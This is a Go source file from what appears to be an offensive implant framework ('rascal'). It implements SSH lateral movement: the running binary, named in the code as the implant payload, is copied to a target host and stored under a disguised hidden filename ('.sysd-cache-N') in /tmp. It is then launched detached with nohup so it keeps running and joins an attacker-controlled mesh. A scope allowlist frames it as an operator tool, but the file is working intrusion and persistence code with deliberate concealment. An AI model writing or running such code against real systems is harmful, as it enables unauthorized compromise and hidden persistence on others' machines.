package lateral

import (
	"bytes"
	"context"
	"fmt"
	"io"
	"os"
	"strings"
	"time"

	"golang.org/x/crypto/ssh"
)

// DeployResult is the outcome of one operator-triggered deployment.
type DeployResult struct {
	Target     string `json:"target"`
	User       string `json:"user"`
	Success    bool   `json:"success"`
	RemotePath string `json:"remote_path,omitempty"`
	Detail     string `json:"detail,omitempty"`
}

// DeployOptions configures a single lateral deployment.
//
// By design this targets EXACTLY ONE host and must be triggered explicitly by
// the operator (no target list, no discovery coupling, no autonomous spread).
// Scope is a MANDATORY default-deny allowlist enforced by ScopeGuard.
type DeployOptions struct {
	Host      string   // one target: host or host:port
	User      string   // SSH user
	Secret    string   // password, or "key:/path/to/key"
	Scope     []string // MANDATORY allowlist (CIDRs / host literals)
	RemoteDir string   // drop directory on the target (default /tmp)
	ExtraArgs []string // explicit launch flags; if nil, mesh-join flags are propagated from os.Args
}

// Deploy copies the running rascal binary to a single, in-scope target over
// SSH and launches it so it joins the same mesh. It is the operator-driven
// lateral-movement primitive: one host per call, gated by ScopeGuard.
//
// A transport error (unreachable/auth failure/push failure) is reported in the
// result's Detail with Success=false and a nil error; only misconfiguration
// (empty/invalid scope, out-of-scope target, unreadable self) returns an error.
func Deploy(ctx context.Context, opt DeployOptions) (DeployResult, error) {
	res := DeployResult{Target: normalizeSSHAddr(opt.Host), User: opt.User}

	// 1. Mandatory scope gate — default-deny.
	guard, err := NewScopeGuard(opt.Scope)
	if err != nil {
		return res, err
	}
	if !guard.Allows(opt.Host) {
		return res, fmt.Errorf("target %q is not within the deployment scope allowlist (refused)", opt.Host)
	}

	// 2. The running binary IS the implant payload.
	self, err := os.Executable()
	if err != nil {
		return res, fmt.Errorf("locate self: %w", err)
	}
	payload, err := os.ReadFile(self)
	if err != nil {
		return res, fmt.Errorf("read self: %w", err)
	}

	// 3. Authenticate + connect (shared with credential validation).
	auth, err := sshAuth(opt.Secret)
	if err != nil {
		return res, err
	}
	client, err := dialSSH(ctx, opt.Host, opt.User, auth)
	if err != nil {
		res.Detail = "connect: " + strings.TrimSpace(err.Error())
		return res, nil
	}
	defer client.Close()

	// 4. Push the binary through a session (no SFTP dependency).
	dir := opt.RemoteDir
	if dir == "" {
		dir = "/tmp"
	}
	remotePath := dir + "/" + remoteName()
	if err := pushFile(client, remotePath, payload); err != nil {
		res.Detail = "push: " + strings.TrimSpace(err.Error())
		return res, nil
	}
	res.RemotePath = remotePath

	// 5. Launch detached with mesh-join flags (PSK preserved, identity dropped).
	args := opt.ExtraArgs
	if args == nil {
		args = propagateArgs(os.Args[1:])
	}
	if err := launchRemote(client, remotePath, args); err != nil {
		res.Detail = "launch: " + strings.TrimSpace(err.Error())
		return res, nil
	}

	res.Success = true
	res.Detail = "deployed and launched at " + remotePath
	return res, nil
}

// pushFile streams data into a remote file via `cat > path && chmod`, using a
// single SSH session's stdin. Avoids any SFTP/scp library.
func pushFile(client *ssh.Client, remotePath string, data []byte) error {
	sess, err := client.NewSession()
	if err != nil {
		return err
	}
	defer sess.Close()

	stdin, err := sess.StdinPipe()
	if err != nil {
		return err
	}
	cmd := fmt.Sprintf("cat > %s && chmod 700 %s", shellQuote(remotePath), shellQuote(remotePath))
	if err := sess.Start(cmd); err != nil {
		return err
	}
	if _, err := io.Copy(stdin, bytes.NewReader(data)); err != nil {
		stdin.Close()
		return err
	}
	stdin.Close() // EOF terminates `cat`
	return sess.Wait()
}

// launchRemote starts the deployed binary detached from the SSH session so it
// keeps running after the connection closes. The trailing `&` lets the login
// shell background it and return immediately.
func launchRemote(client *ssh.Client, remotePath string, args []string) error {
	sess, err := client.NewSession()
	if err != nil {
		return err
	}
	defer sess.Close()

	full := shellQuote(remotePath)
	for _, a := range args {
		full += " " + shellQuote(a)
	}
	cmd := fmt.Sprintf("nohup %s >/dev/null 2>&1 </dev/null &", full)
	return sess.Run(cmd)
}

// remoteName returns an unobtrusive filename for the dropped binary. It is
// time-seeded only to avoid clobbering a concurrent drop; it carries no
// framework-identifying string.
func remoteName() string {
	return fmt.Sprintf(".sysd-cache-%d", time.Now().UnixNano()%1000000)
}

// shellQuote single-quotes s for safe use in a remote /bin/sh command line.
func shellQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
}

// propagateArgs reconstructs the launch flags for the deployed copy from the
// current process's args. Unlike persist.go's sanitizeArgs it deliberately
// PRESERVES the PSK and bootstrap flags — the copy must carry them to join the
// same mesh. It drops only -identity (and its value) so the copy generates a
// fresh identity instead of colliding on the deployer's identity path.
func propagateArgs(args []string) []string {
	var out []string
	skip := false
	for _, a := range args {
		if skip {
			skip = false
			continue
		}
		if a == "-identity" || a == "--identity" || a == "-i" || a == "--i" {
			skip = true // drop the space-separated value too
			continue
		}
		if strings.HasPrefix(a, "-identity=") || strings.HasPrefix(a, "--identity=") ||
			strings.HasPrefix(a, "-i=") || strings.HasPrefix(a, "--i=") {
			continue
		}
		out = append(out, a)
	}
	return out
}
